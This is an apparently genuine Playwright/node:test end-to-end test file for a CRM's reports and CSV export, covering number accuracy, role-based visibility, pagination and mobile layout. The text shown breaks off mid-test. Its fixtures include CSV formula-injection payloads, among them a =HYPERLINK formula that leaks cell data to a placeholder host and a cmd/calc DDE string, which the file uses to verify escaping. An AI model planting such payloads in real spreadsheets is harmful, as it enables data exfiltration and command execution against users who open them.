/**
 * QA Fase 07c (Relatórios): números contra uma conta independente, quem vê o quê,
 * CSV (formato, fórmula, RLS, paginação) e telas no celular, no Supabase de DESENVOLVIMENTO.
 *
 * A "conta de conferência" lê as linhas cruas com o administrador e soma aqui, sem usar
 * as funções crm.report_*. Os negócios de Vendas são as passagens no funil de Vendas (08.1a). Contas "e2e-f051-qa-f07c-*" são desativadas no fim; atividades
 * são apagadas, negócios e clientes "[E2E]" desta execução são arquivados.
 *
 * Com o `npm run dev` aberto:
 *   node --env-file=.env.e2e.local --import tsx --test --test-concurrency=1 tests/e2e/fase07c-qa.e2e.ts
 * (SHOTS=<pasta> salva capturas.)
 */
import { after, before, describe, test } from "node:test";
import assert from "node:assert/strict";
import { mkdirSync, readFileSync } from "node:fs";
import { chromium, type Browser, type Page } from "playwright";
import {
  account, adminA, COMPANY_A as A, COMPANY_B as B, crm, deactivate, excluir, listMembers, mk, provisionTemp, signIn, URL_,
  type Account, type Row, type Session,
} from "./fase051-contas.ts";
import { OFFLINE_MESSAGE } from "../../src/core/shared/network-error.ts";
import { fortalezaDay } from "../../src/modules/calendar/domain/calendar.ts";
import { fetchOverdueActivities } from "../../src/modules/calendar/services/calendar-service.ts";
import { toCsv } from "../../src/modules/reports/domain/csv.ts";
import { activitiesTable, clientsTable, dealsTable, sellersTable } from "../../src/modules/reports/domain/export.ts";
import { formatRate, reportPeriod } from "../../src/modules/reports/domain/report.ts";
import { formatBRL } from "../../src/modules/sales-pipeline/domain/pipeline.ts";
import {
  fetchExportActivities, fetchExportClients, fetchExportDeals, fetchSourceNames, fetchTeamNames,
} from "../../src/modules/reports/services/export-service.ts";
import { fetchReport } from "../../src/modules/reports/services/report-service.ts";
import type { Report, ReportQuery } from "../../src/modules/reports/types.ts";

const env = process.env;
const BASE = env.E2E_BASE_URL ?? "http://localhost:3100";
const SHOTS = env.SHOTS ?? "";
const RUN = `qa07c-${Date.now().toString(36)}`;
const today = fortalezaDay(new Date().toISOString());
const month = reportPeriod("month", today);
const LONG_REASON = `Semmotivo${"x".repeat(150)}`;
const FORMULA = '=HYPERLINK("http://exemplo.invalid/?v="&A1;"clique")';

type Db = NonNullable<Parameters<typeof fetchReport>[1]>;
const db = (s: { c: Session["c"] }) => crm(s) as unknown as Db;

let admin: Session, adminB: Session, pending: Session;
let manager: Account, supervisor: Account, v1: Account, v2: Account, off: Account;
let pendingId = "";
let sources: Row[] = [];
let stages: Row[] = [];
let browser: Browser;

async function deal(owner: Session, title: string, opts: {
  value?: string | null; end?: "won" | "lost"; reason?: string; client?: Row; opp?: Row;
} = {}) {
  const made = await crm(owner).rpc("create_opportunity", {
    p_company_id: A, p_client_id: null,
    p_client: { name: `[E2E] Cli ${title} ${RUN}`, client_type: "pf", phone: "85988887777", ...opts.client },
    p_opportunity: { title: `[E2E] ${title} ${RUN}`, estimated_value: opts.value ?? "", owner_id: owner.id, ...opts.opp },
  });
  assert.equal(made.error, null, made.error?.message);
  const o = made.data as Row;
  if (opts.end) {
    const stage = stages.find((s) => s.stage_type === opts.end)!;
    const moved = await crm(owner).rpc("move_opportunity", {
      p_opportunity_id: o.id, p_to_stage_id: stage.id, p_expected_stage_id: o.stage_id,
      p_lost_reason: opts.end === "lost" ? opts.reason ?? "Preço" : null, p_note: null,
    });
    assert.equal(moved.error, null, moved.error?.message);
  }
  return { id: o.id as string, client_id: o.client_id as string };
}

async function activity(by: Session, ownerId: string, d: { id: string; client_id: string } | null, title: string, due: string, done: string | null = null, extra: Row = {}) {
  const r = await crm(by).from("activities").insert({
    company_id: A, activity_type: "call", owner_id: ownerId, opportunity_id: d?.id ?? null, client_id: d?.client_id ?? null,
    title: `[E2E] ${title} ${RUN}`, due_at: due, completed_at: done, ...extra,
  }).select("id").single();
  assert.equal(r.error, null, r.error?.message);
  return (r.data as Row).id as string;
}

async function all(table: string, columns: string) {
  const rows: Row[] = [];
  for (;;) {
    const r = await crm(admin).from(table).select(columns).eq("company_id", A).order("id").range(rows.length, rows.length + 999);
    assert.equal(r.error, null, r.error?.message);
    rows.push(...(r.data as unknown as Row[]));
    if (r.data!.length < 1000) return rows;
  }
}

type Raw = Awaited<ReturnType<typeof readRaw>>;
async function readRaw() {
  const [cards, passages, activities, clients, settings, members] = await Promise.all([
    all("opportunities", "id, owner_id, client_id, estimated_value, lead_source_id, archived_at"),
    all("card_passages", "id, opportunity_id, stage_id, responsible_id, entered_at, won_at, lost_at, lost_reason, last_movement_at, removed_at"),
    all("activities", "id, owner_id, opportunity_id, client_id, due_at, completed_at"),
    all("clients", "id, archived_at, created_by"),
    crm(admin).from("company_settings").select("stalled_days, proposal_stage_keys").eq("company_id", A).maybeSingle(),
    listMembers(admin),
  ]);
  // Negócio de Vendas = passagem em Vendas: etapa, datas e responsável vêm dela.
  const sales = new Set(stages.map((s) => s.id));
  const cardOf = new Map(cards.map((c) => [c.id, c]));
  const deals: Row[] = passages.filter((p) => !p.removed_at && sales.has(p.stage_id)).map((p) => {
    const card = cardOf.get(p.opportunity_id)!;
    return {
      ...card, card_owner_id: card.owner_id, owner_id: p.responsible_id, stage_id: p.stage_id, created_at: p.entered_at,
      won_at: p.won_at, lost_at: p.lost_at, lost_reason: p.lost_reason, last_movement_at: p.last_movement_at,
    };
  });
  return { cards, deals, activities, clients, settings: settings.data as Row | null, members: members.data };
}

type Filter = { from: string; to: string; owner?: string; source?: string; stage?: string };

/** Conta de conferência. `viewer` = vendedor (só o que o RLS dele deixa ver); null = vê tudo. */
function check(raw: Raw, f: Filter, viewer: string | null) {
  const start = Date.parse(`${f.from}T00:00:00-03:00`);
  const end = Date.parse(`${f.to}T00:00:00-03:00`) + 86_400_000;
  const inside = (v: unknown) => !!v && Date.parse(v as string) >= start && Date.parse(v as string) < end;
  const now = Date.now();
  const days = Number(raw.settings?.stalled_days ?? 7);
  const keys = (raw.settings?.proposal_stage_keys as string[] | undefined) ?? ["proposal_drafting", "proposal_sent"];
  const stageOf = new Map(stages.map((s) => [s.id, s]));
  const value = (d: Row) => Number(d.estimated_value ?? 0);
  const rate = (w: number, l: number) => (w + l === 0 ? null : Math.round((w / (w + l)) * 10000) / 10000);
  const money = (n: number) => Math.round(n * 100) / 100;

  const seenDeals = raw.deals.filter((d) => !viewer || d.owner_id === viewer);
  const deals = seenDeals.filter((d) => !d.archived_at && (!f.owner || d.owner_id === f.owner)
    && (!f.source || d.lead_source_id === f.source) && (!f.stage || d.stage_id === f.stage));
  const type = (d: Row) => stageOf.get(d.stage_id)!.stage_type;
  const won = (d: Row) => type(d) === "won" && inside(d.won_at);
  const lost = (d: Row) => type(d) === "lost" && inside(d.lost_at);
  const open = deals.filter((d) => type(d) === "open");

  // Atividades (07d): arquivado vale pelo negócio real, mesmo o que a pessoa não vê; origem e
  // etapa só pelo negócio que o responsável pela atividade enxerga.
  const goneClients = new Set(raw.clients.filter((c) => c.archived_at).map((c) => c.id));
  const goneDeals = new Set(raw.cards.filter((d) => d.archived_at || goneClients.has(d.client_id)).map((d) => d.id));
  const seesEvery = new Set(raw.members.filter((m) => ["admin", "manager", "supervisor"].includes(m.commercial_role as string)).map((m) => m.user_id));
  const matching = (a: Row) => raw.deals.some((d) => d.id === a.opportunity_id
    && (!f.source || d.lead_source_id === f.source) && (!f.stage || d.stage_id === f.stage)
    && (!a.owner_id || d.card_owner_id === a.owner_id || seesEvery.has(a.owner_id)));
  const tasks = raw.activities.filter((a) => (!viewer || a.owner_id === viewer)
    && !goneDeals.has(a.opportunity_id) && !goneClients.has(a.client_id)
    && (!f.owner || a.owner_id === f.owner) && ((!f.source && !f.stage) || matching(a)));
  const late = (a: Row) => !a.completed_at && Date.parse(a.due_at as string) < now;

  const wonCount = deals.filter(won).length;
  const lostCount = deals.filter(lost).length;
  const summary = {
    now: {
      open_count: open.length,
      open_value: money(open.reduce((s, d) => s + value(d), 0)),
      proposal_count: open.filter((d) => keys.includes(stageOf.get(d.stage_id)!.stage_key as string)).length,
      stalled_count: open.filter((d) => Date.parse(d.last_movement_at as string) <= now - days * 86_400_000).length,
      stalled_days: days,
      overdue_count: tasks.filter(late).length,
    },
    in_period: {
      new_count: deals.filter((d) => inside(d.created_at)).length,
      won_count: wonCount,
      won_value: money(deals.filter(won).reduce((s, d) => s + value(d), 0)),
      lost_count: lostCount,
      conversion_rate: rate(wonCount, lostCount),
      done_count: tasks.filter((a) => inside(a.completed_at)).length,
    },
  };

  const sellerIds = new Set(raw.members.filter((m) => m.is_active && m.commercial_role === "seller").map((m) => m.user_id as string));
  const ids = new Set<string | null>([...deals.map((d) => d.owner_id as string | null), ...tasks.filter(late).map((a) => a.owner_id as string | null)]);
  for (const id of sellerIds) if (!f.owner || f.owner === id) ids.add(id);
  const sellers = new Map<string | null, object>();
  for (const id of ids) {
    if (viewer && id !== viewer) continue;
    const own = deals.filter((d) => d.owner_id === id);
    const n = { new_count: own.filter((d) => inside(d.created_at)).length, won_count: own.filter(won).length, lost_count: own.filter(lost).length, overdue_count: tasks.filter((a) => a.owner_id === id && late(a)).length };
    if (!sellerIds.has(id!) && n.new_count + n.won_count + n.lost_count + n.overdue_count === 0) continue;
    sellers.set(id, { ...n, won_value: money(own.filter(won).reduce((s, d) => s + value(d), 0)), conversion_rate: rate(n.won_count, n.lost_count) });
  }

  const reasons = new Map<string, { n: number; v: number }>();
  for (const d of deals.filter(lost)) {
    const key = (String(d.lost_reason ?? "").replace(/\s+/g, " ").trim() || "Sem motivo informado").toLowerCase();
    const r = reasons.get(key) ?? { n: 0, v: 0 };
    reasons.set(key, { n: r.n + 1, v: money(r.v + value(d)) });
  }
  const top = [...reasons.values()].sort((a, b) => b.n - a.n || b.v - a.v).slice(0, 5).map((r) => [r.n, r.v]);
  return { summary, sellers, top };
}

function simplify(r: Report) {
  return {
    summary: {
      now: { ...r.now, open_value: Number(r.now.open_value) },
      in_period: { ...r.in_period, won_value: Number(r.in_period.won_value), conversion_rate: r.in_period.conversion_rate === null ? null : Number(r.in_period.conversion_rate) },
    },
    sellers: new Map(r.sellers.map((s) => [s.user_id, {
      new_count: Number(s.new_count), won_count: Number(s.won_count), lost_count: Number(s.lost_count), overdue_count: Number(s.overdue_count),
      won_value: Number(s.won_value), conversion_rate: s.conversion_rate === null ? null : Number(s.conversion_rate),
    }])),
    top: r.loss_reasons.map((x) => [Number(x.lost_count), Number(x.lost_value)]),
  };
}

const q = (f: Filter): ReportQuery => ({ companyId: A, from: f.from, to: f.to, ownerId: f.owner, sourceId: f.source, stageId: f.stage });
const report = (s: Session, f: Filter) => fetchReport(q(f), db(s));

/** Parser de CSV com ";" e aspas, para olhar célula por célula. */
function parseCsv(text: string) {
  const rows: string[][] = [[]];
  let cell = "";
  let quoted = false;
  for (let i = text.charCodeAt(0) === 0xfeff ? 1 : 0; i < text.length; i++) {
    const ch = text[i];
    if (quoted) {
      if (ch === '"' && text[i + 1] === '"') { cell += '"'; i++; } else if (ch === '"') quoted = false; else cell += ch;
    } else if (ch === '"') quoted = true;
    else if (ch === ";") { rows.at(-1)!.push(cell); cell = ""; }
    else if (ch === "\r" && text[i + 1] === "\n") { rows.at(-1)!.push(cell); cell = ""; rows.push([]); i++; }
    else cell += ch;
  }
  rows.pop();
  return rows;
}

async function csvFor(s: Session, f: Filter) {
  const query = q(f);
  const [deals, clients, activities, team, names] = await Promise.all([
    fetchExportDeals(query, db(s)), fetchExportClients(query, db(s)), fetchExportActivities(query, db(s)),
    fetchTeamNames(A, db(s)), fetchSourceNames(A, db(s)),
  ]);
  return {
    deals: parseCsv(toCsv(dealsTable(deals, f.from, f.to, team, names))),
    clients: parseCsv(toCsv(clientsTable(clients, names))),
    activities: parseCsv(toCsv(activitiesTable(activities, query, team, new Date()))),
    sellers: parseCsv(toCsv(sellersTable((await report(s, f)).sellers, f.from, f.to))),
  };
}
const column = (rows: string[][], name: string) => {
  const i = rows[0].indexOf(name);
  assert.ok(i >= 0, `coluna ${name}`);
  return rows.slice(1).map((r) => r[i]);
};
const mineRows = (rows: string[][]) => rows.slice(1).filter((r) => r.some((c) => c.includes(RUN)));

let dV1: { id: string; client_id: string };
let dV2Gone: { id: string; client_id: string };
let dFormula: { id: string; client_id: string };

before(async () => {
  if (SHOTS) mkdirSync(SHOTS, { recursive: true });
  admin = await adminA();
  adminB = await signIn(env.CRM_TEST_ADMIN_B_EMAIL!, env.CRM_TEST_ADMIN_B_PASSWORD!);
  manager = await account(admin, "f07c-ger", "[E2E] QA Gerente 07C", "manager");
  supervisor = await account(admin, "f07c-sup", "[E2E] QA Supervisor 07C", "supervisor");
  v1 = await account(admin, "f07c-v1", `[E2E] QA Vendedor ${"Sobrenomecomprido".repeat(4)} 07C`, "seller");
  v2 = await account(admin, "f07c-v2", "[E2E] QA Vendedor Dois 07C", "seller");
  off = await account(admin, "f07c-off", "[E2E] QA Desligado 07C", "seller");
  const temp = await provisionTemp(admin, "e2e-f051-qa-f07c-pend@example.com", "[E2E] QA Pendente 07C", "seller");
  pending = await signIn("e2e-f051-qa-f07c-pend@example.com", temp.temp);
  pendingId = temp.userId;

  const st = await crm(admin).from("pipeline_stages").select("id, stage_type, stage_key, name, pipelines!inner(is_sales)")
    .eq("company_id", A).eq("pipelines.is_sales", true);
  assert.equal(st.error, null, st.error?.message);
  stages = st.data as Row[];
  const so = await crm(admin).from("lead_sources").select("id, name").eq("company_id", A).order("name");
  sources = so.data as Row[];
  assert.ok(sources.length > 0, "sem origem cadastrada");
  const source = sources[0].id;

  dV1 = await deal(v1, "Aberto v1", { value: "15000.50", opp: { lead_source_id: source } });
  await deal(v1, "Ganho v1", { value: "999999999999.99", end: "won", opp: { lead_source_id: source } });
  await deal(v1, "Perdido v1", { value: "100.10", end: "lost", reason: LONG_REASON });
  const dV2 = await deal(v2, "Ganho v2", { value: "500", end: "won" });
  dV2Gone = await deal(v2, "Arquivar v2", { value: "700" });
  dFormula = await deal(v1, "+1+1", {
    value: "10",
    client: { name: `${FORMULA} ${RUN}`, city: "@SOMA(1;1)", email: "" },
    opp: { title: `+1+1 ${RUN}`, project_type: "-2+3+cmd|' /C calc'!A0" },
  });
  await deal(off, "Ganho desligado", { value: "42", end: "won" });

  const soon = new Date(Date.now() + 86_400_000).toISOString();
  const past = new Date(Date.now() - 3_600_000).toISOString();
  await activity(v1, v1.id, dV1, "atrasada v1", past);
  await activity(v1, v1.id, dV1, "feita v1", past, new Date().toISOString());
  await activity(v2, v2.id, dV2Gone, "futura v2", soon);
  await activity(v1, v1.id, dFormula, "@nota", past, null, { description: `\t=1+1; "aspas"\nsegunda linha ${RUN}` });
  // Bordas do mês em Fortaleza (abril de 2021): só as duas do meio contam.
  for (const [label, at] of [["marco", "2021-03-31T23:59:59-03:00"], ["abril-ini", "2021-04-01T00:00:00-03:00"],
    ["abril-fim", "2021-04-30T23:59:59-03:00"], ["maio", "2021-05-01T00:00:00-03:00"]]) {
    await activity(v2, v2.id, dV2, `borda ${label}`, at, at);
  }
  await deactivate(admin, [off.id]);
  browser = await chromium.launch();
});

after(async () => {
  await browser?.close();
  if (!admin) return;
  const now = new Date().toISOString();
  await crm(admin).from("activities").delete().eq("company_id", A).like("title", `%${RUN}%`);
  await crm(admin).from("opportunities").update({ archived_at: now }).eq("company_id", A).like("title", `%${RUN}%`);
  await crm(admin).from("clients").update({ archived_at: now }).eq("company_id", A).like("name", `%${RUN}%`);
  await excluir(admin, [manager?.id, supervisor?.id, v1?.id, v2?.id, off?.id, pendingId].filter(Boolean) as string[]);
});

describe("números contra a conta de conferência", () => {
  const cases = () => [
    ["este mês", { ...month }],
    ["mês passado", reportPeriod("last_month", today)],
    ["esta semana", reportPeriod("week", today)],
    ["desde 2000", { from: "2000-01-01", to: "2100-12-31" }],
    ["vendedor v1", { ...month, owner: v1.id }],
    ["origem", { ...month, source: sources[0].id as string }],
    ["etapa ganho", { ...month, stage: stages.find((s) => s.stage_type === "won")!.id as string }],
    ["vendedor + origem", { ...month, owner: v1.id, source: sources[0].id as string }],
  ] as [string, Filter][];

  for (const role of ["admin", "gerente", "supervisor", "vendedor v1", "vendedor v2"] as const) {
    test(`${role}: cartões, tabela e motivos batem em 8 combinações`, async () => {
      const who = { admin, gerente: manager, supervisor, "vendedor v1": v1, "vendedor v2": v2 }[role];
      const viewer = role.startsWith("vendedor") ? who.id : null;
      const raw = await readRaw();
      for (const [label, f] of cases()) {
        const got = simplify(await report(who, f));
        const want = check(raw, f, viewer);
        assert.deepEqual(got.summary, want.summary, `${role} / ${label}: cartões`);
        assert.deepEqual(got.sellers, want.sellers, `${role} / ${label}: tabela`);
        assert.deepEqual(got.top, want.top, `${role} / ${label}: motivos`);
      }
    });
  }

  test("virada de mês em Fortaleza: 23:59:59 e 00:00:00 caem no mês certo", async () => {
    const april = { from: "2021-04-01", to: "2021-04-30", owner: v2.id };
    assert.equal((await report(manager, april)).in_period.done_count, 2);
    const csv = await csvFor(manager, april);
    assert.deepEqual(column(csv.activities, "Concluída em").sort(), ["01/04/2021 00:00", "30/04/2021 23:59"]);
    assert.equal((await report(manager, { from: "2021-04-30", to: "2021-04-30", owner: v2.id })).in_period.done_count, 1);
  });
});

describe("quem vê o quê", () => {
  test("vendedor forçando o id de outra pessoa na API não recebe número nem nome", async () => {
    for (const other of [v2.id, manager.id, off.id]) {
      const r = await report(v1, { ...month, owner: other });
      assert.deepEqual(r.sellers, []);
      assert.deepEqual(r.loss_reasons, []);
      assert.equal(r.in_period.won_count + r.in_period.new_count + r.now.open_count + r.now.overdue_count + r.in_period.done_count, 0);
      const csv = await csvFor(v1, { ...month, owner: other });
      assert.equal(csv.deals.length, 1);
      assert.equal(csv.activities.length, 1);
    }
    for (const fn of ["report_sellers", "report_summary", "report_loss_reasons"]) {
      const r = await crm(v1).rpc(fn, { p_company_id: A, p_from: month.from, p_to: month.to, p_owner_id: v2.id });
      assert.equal(r.error, null, `${fn}: ${r.error?.message}`);
      assert.ok(!JSON.stringify(r.data).includes("Dois"), fn);
    }
    const own = await report(v1, month);
    assert.deepEqual(own.sellers.map((s) => s.user_id), [v1.id]);
  });

  test("tabela por vendedor só tem gente desta empresa; desligado só aparece enquanto tem número", async () => {
    const members = new Set((await listMembers(admin)).data.map((m) => m.user_id));
    const r = await report(manager, month);
    assert.deepEqual(r.sellers.filter((s) => s.user_id && !members.has(s.user_id)), []);
    assert.ok(r.sellers.some((s) => s.user_id === off.id && Number(s.won_count) === 1), "venda do desligado some do total");
    const april = await report(manager, { from: "2001-01-01", to: "2001-01-31" });
    assert.ok(!april.sellers.some((s) => s.user_id === off.id && !Number(s.overdue_count)), "desligado zerado na tabela");
    const bNames = ((await crm(adminB).rpc("company_directory", { p_company_id: B })).data as Row[]);
    const onlyB = bNames.filter((m) => !members.has(m.user_id as string));
    assert.ok(onlyB.length > 0, "empresa B sem gente própria");
    for (const m of onlyB) assert.ok(!r.sellers.some((s) => s.user_id === m.user_id), "pessoa de outra empresa na tabela");
  });

  test("sem login, outra empresa, desligado e primeiro acesso pendente: nada", async () => {
    const anon = { c: mk() };
    const args = { p_company_id: A, p_from: month.from, p_to: month.to };
    for (const fn of ["report_overview", "report_summary", "report_sellers", "report_loss_reasons"]) {
      for (const [label, who] of [["sem login", anon], ["admin da empresa B", adminB], ["desligado", off], ["primeiro acesso", pending]] as const) {
        const r = await crm(who).rpc(fn, args);
        assert.ok(r.error, `${label} chamou ${fn}`);
        assert.equal(r.data, null);
      }
      const other = await crm(manager).rpc(fn, { ...args, p_company_id: B });
      assert.equal(other.error?.code, "42501", `${fn} na empresa B`);
    }
    for (const [label, who] of [["admin B", adminB], ["desligado", off], ["primeiro acesso", pending], ["sem login", anon]] as const) {
      for (const table of ["clients", "opportunities", "activities", "lead_sources"]) {
        const r = await crm(who).from(table).select("id").eq("company_id", A).limit(1);
        assert.equal((r.data ?? []).length, 0, `${label} leu ${table}`);
      }
    }
    const b = await crm(adminB).rpc("report_overview", { ...args, p_company_id: B, p_owner_id: v1.id, p_source_id: sources[0].id });
    assert.equal(b.error, null, b.error?.message);
    assert.equal((b.data as Report).in_period.new_count, 0);
  });

  test("datas erradas viram aviso em português, sem número", async () => {
    for (const [from, to] of [["2026-02-02", "2026-02-01"], ["1999-12-31", "2026-01-01"], ["2026-01-01", "2101-01-01"], [null, "2026-01-01"], ["2026-02-30", "2026-03-01"], ["infinity", "infinity"], ["ontem", "hoje"]]) {
      const r = await crm(manager).rpc("report_overview", { p_company_id: A, p_from: from, p_to: to });
      assert.equal(r.data, null, `${from} a ${to} trouxe número`);
      assert.ok(r.error, `${from} a ${to} sem erro`);
      await assert.rejects(report(manager, { from: from as string, to: to as string }), (e: Error) => !/[a-z] out of range|invalid input/i.test(e.message));
    }
  });
});

describe("CSV", () => {
  for (const role of ["vendedor", "supervisor", "gerente"] as const) {
    test(`${role}: negócios, clientes e atividades batem com a tela e com o RLS`, async () => {
      const who = { vendedor: v1, supervisor, gerente: manager }[role];
      for (const f of [{ ...month }, { ...month, owner: role === "vendedor" ? undefined : v1.id }] as Filter[]) {
        const r = await report(who, f);
        const csv = await csvFor(who, f);
        const sim = (name: string) => column(csv.deals, name).filter((x) => x === "Sim").length;
        assert.equal(sim("Novo no período"), r.in_period.new_count, "novos");
        assert.equal(sim("Ganho no período"), r.in_period.won_count, "ganhos");
        assert.equal(sim("Perdido no período"), r.in_period.lost_count, "perdidos");
        const flag = column(csv.deals, "Ganho no período");
        const sold = column(csv.deals, "Valor (R$)").reduce((s, v, i) => s + (flag[i] === "Sim" ? Number(v.replace(",", ".") || 0) : 0), 0);
        assert.equal(Math.round(sold * 100), Math.round(Number(r.in_period.won_value) * 100), "valor vendido");
        const done = column(csv.activities, "Concluída em").filter((v) => {
          if (!v) return false;
          const day = v.slice(0, 10).split("/").reverse().join("-");
          return day >= f.from && day <= f.to;
        });
        assert.equal(done.length, r.in_period.done_count, "atividades concluídas");
      }
      // Nada que a pessoa não veja nas outras telas: a mesma consulta do Funil e de Clientes.
      const csv = await csvFor(who, month);
      const visibleDeals = await crm(who).from("opportunities").select("title").eq("company_id", A).like("title", `%${RUN}%`).is("archived_at", null);
      const visibleClients = await crm(who).from("clients").select("name").eq("company_id", A).like("name", `%${RUN}%`).is("archived_at", null);
      assert.equal(mineRows(csv.deals).length, visibleDeals.data!.length, "negócios");
      assert.equal(mineRows(csv.clients).length, visibleClients.data!.length, "clientes");
      if (role === "vendedor") {
        for (const rows of [csv.deals, csv.clients, csv.activities, csv.sellers]) {
          assert.ok(!JSON.stringify(rows).includes("Ganho v2") && !JSON.stringify(rows).includes("Vendedor Dois"), "dado do v2 no CSV do v1");
        }
        assert.equal(csv.sellers.length, 2);
      }
    });
  }

  test("outra empresa: os CSV da empresa B não têm nada desta execução e os da A não saem para o admin B", async () => {
    const asB = await fetchExportDeals(q(month), db(adminB));
    assert.equal(asB.length, 0);
    assert.equal((await fetchExportClients({ companyId: A }, db(adminB))).length, 0);
    assert.equal((await fetchExportActivities(q(month), db(adminB))).length, 0);
    const own = await fetchExportClients({ companyId: B }, db(adminB));
    assert.ok(!JSON.stringify(own).includes(RUN));
  });

  test("fórmula: nada digitado começa a célula com = + - @, tab ou enter", async () => {
    const csv = await csvFor(manager, month);
    for (const [name, rows] of Object.entries(csv)) {
      for (const row of rows.slice(1)) {
        for (const cell of row) assert.ok(!/^[=+\-@\t\r\n]/.test(cell) || /^-?\d+(,\d+)?%?$/.test(cell), `${name}: ${JSON.stringify(cell.slice(0, 60))}`);
      }
    }
    assert.ok(column(csv.clients, "Nome").includes(`'${FORMULA} ${RUN}`), "nome com =HYPERLINK sem apóstrofo");
    assert.ok(column(csv.deals, "Cliente").includes(`'${FORMULA} ${RUN}`));
    assert.ok(column(csv.deals, "Negócio").includes(`'+1+1 ${RUN}`));
    assert.ok(column(csv.deals, "Tipo de projeto").some((c) => c.startsWith("'-2+3")));
    assert.ok(column(csv.clients, "Cidade").includes("'@SOMA(1;1)"));
    assert.ok(column(csv.activities, "Descrição").some((c) => c.includes("=1+1") && c.includes("\nsegunda linha")));
    for (const rows of Object.values(csv)) for (const row of rows) assert.equal(row.length, rows[0].length, "coluna a mais: ';' ou quebra de linha vazou");
  });

  test("mais de 1000 linhas: paginação junta tudo, sem repetir e sem laço infinito", async () => {
    for (const total of [0, 999, 1000, 1001, 2500]) {
      const rows = Array.from({ length: total }, (_, i) => ({ name: `c${i}`, client_type: "pf" }));
      let calls = 0;
      const chain = () => {
        const query: Record<string, unknown> = {};
        for (const m of ["select", "eq", "is", "order"]) query[m] = () => query;
        query.range = async (a: number, b: number) => { calls++; return { data: rows.slice(a, b + 1).slice(0, 1000), error: null, count: total }; };
        return query;
      };
      const got = await fetchExportClients({ companyId: A }, { from: chain } as unknown as Db);
      assert.equal(got.length, total);
      assert.equal(new Set(got.map((c) => c.name)).size, total);
      assert.equal(calls, Math.max(1, Math.ceil(total / 1000)));
    }
  });
});

/** D42: atividade de negócio arquivado não conta. Vale também quando o dono da atividade não é o do negócio. */
describe("negócio arquivado de outra pessoa", () => {
  test("atividade do v1 num negócio arquivado do v2: vendedor e supervisor veem o mesmo número", async () => {
    const before1 = (await report(supervisor, { ...month, owner: v1.id })).now.overdue_count;
    await activity(supervisor, v1.id, dV2Gone, "no negocio do v2", new Date(Date.now() - 7_200_000).toISOString());
    const archived = await crm(admin).from("opportunities").update({ archived_at: new Date().toISOString() }).eq("id", dV2Gone.id);
    assert.equal(archived.error, null, archived.error?.message);
    const boss = (await report(supervisor, { ...month, owner: v1.id })).now.overdue_count;
    const self = (await report(v1, month)).now.overdue_count;
    assert.equal(boss, before1, "o supervisor passou a contar a atividade do negócio arquivado");
    assert.equal(self, boss, `vendedor vê ${self} atrasadas e o supervisor vê ${boss} para a mesma pessoa`);

    // A lista do Calendário e o CSV mostram o mesmo número do cartão, para o vendedor e o supervisor.
    const tomorrow = fortalezaDay(new Date(Date.now() + 86_400_000).toISOString());
    for (const who of [v1, supervisor]) {
      const listed = await fetchOverdueActivities({ companyId: A, before: tomorrow, ownerId: v1.id }, db(who));
      const csv = await fetchExportActivities(q({ ...month, owner: v1.id }), db(who));
      assert.equal(listed.length, boss, "lista do Calendário");
      assert.equal(csv.filter((a) => !a.completed_at && Date.parse(a.due_at) < Date.now()).length, boss, "CSV");
      for (const title of [...listed, ...csv].map((a) => a.title)) assert.ok(!title.includes("no negocio do v2"), title);
    }
  });

  test("filtro de origem não revela o negócio do colega: não entra para ninguém", async () => {
    const source = sources[0].id as string;
    const other = await deal(v2, "Origem v2", { opp: { lead_source_id: source } });
    const count = async (who: Session) => (await report(who, { ...month, owner: v1.id, source })).now.overdue_count;
    const before1 = await count(supervisor);
    await activity(supervisor, v1.id, other, "no negocio com origem", new Date(Date.now() - 7_200_000).toISOString());
    for (const who of [v1, supervisor]) {
      assert.equal(await count(who), before1);
      const titles = async (f: Filter) => (await fetchExportActivities(q(f), db(who))).map((a) => a.title);
      assert.ok((await titles({ ...month, owner: v1.id })).some((t) => t.includes("no negocio com origem")), "sem filtro aparece");
      assert.ok(!(await titles({ ...month, owner: v1.id, source })).some((t) => t.includes("no negocio com origem")), "com filtro não");
    }
  });
});

/* ------------------------------------------------------------------ telas */

async function withPage(who: Session, width: number, run: (page: Page) => Promise<void>) {
  const context = await browser.newContext({
    locale: "pt-BR", timezoneId: "America/Fortaleza",
    ...(width < 800 ? { viewport: { width, height: 780 }, isMobile: true, hasTouch: true, deviceScaleFactor: 2 } : { viewport: { width, height: 860 } }),
  });
  try {
    const page = await context.newPage();
    page.setDefaultTimeout(20_000);
    page.setDefaultNavigationTimeout(90_000);
    const errors: string[] = [];
    page.on("pageerror", (e) => errors.push(e.message));
    await page.goto(`${BASE}/entrar`);
    await page.getByLabel("E-mail").fill(who.email);
    await page.getByLabel("Senha", { exact: true }).fill(who.password);
    await page.getByRole("button", { name: "Entrar", exact: true }).click();
    await page.waitForURL((u) => !u.pathname.startsWith("/entrar"));
    await page.goto(`${BASE}/relatorios`);
    await page.getByRole("heading", { name: "No período" }).waitFor();
    await run(page);
    assert.deepEqual(errors, []);
  } finally {
    await context.close();
  }
}

async function fits(page: Page, name: string) {
  const bad = await page.evaluate(() => {
    const d = document.documentElement;
    const out = [...document.querySelectorAll("main *")].filter((e) => {
      const b = e.getBoundingClientRect();
      return b.width > 0 && (b.right > innerWidth + 1 || b.left < -1) && !e.closest(".sr-only");
    });
    return { wide: d.scrollWidth - d.clientWidth, out: out.slice(0, 3).map((e) => `${e.tagName}.${e.className}`.slice(0, 80)) };
  });
  if (SHOTS) {
    await page.waitForTimeout(600);
    await page.screenshot({ path: `${SHOTS}/${name}.png`, fullPage: true });
  }
  assert.deepEqual(bad, { wide: 0, out: [] }, name);
}

describe("telas", () => {
  for (const width of [360, 320]) {
    test(`${width} px: vendedor, supervisor, gerente e admin sem rolagem lateral (nome longo, valor enorme, motivo sem espaço)`, async () => {
      for (const [role, who] of [["vendedor", v1], ["supervisor", supervisor], ["gerente", manager], ["admin", admin]] as const) {
        await withPage(who, width, async (page) => {
          await page.getByRole("button", { name: /^Filtros/ }).click();
          await page.getByLabel("Origem").waitFor();
          const sellerFilter = await page.getByLabel("Vendedor", { exact: true }).count();
          const table = await page.getByRole("heading", { name: "Desempenho por vendedor" }).count();
          assert.deepEqual([sellerFilter, table], role === "vendedor" ? [0, 0] : [1, 1], role);
          if (role === "vendedor") {
            const body = await page.locator("main").innerText();
            assert.ok(!body.includes("Vendedor Dois"), "nome de outro vendedor na tela");
          }
          await fits(page, `${width}-${role}`);
        });
      }
    });
  }

  test("datas impossíveis digitadas não derrubam a tela nem exportam", () =>
    withPage(manager, 360, async (page) => {
      await page.getByRole("radio", { name: "Escolher datas" }).click();
      const from = page.getByLabel("De", { exact: true });
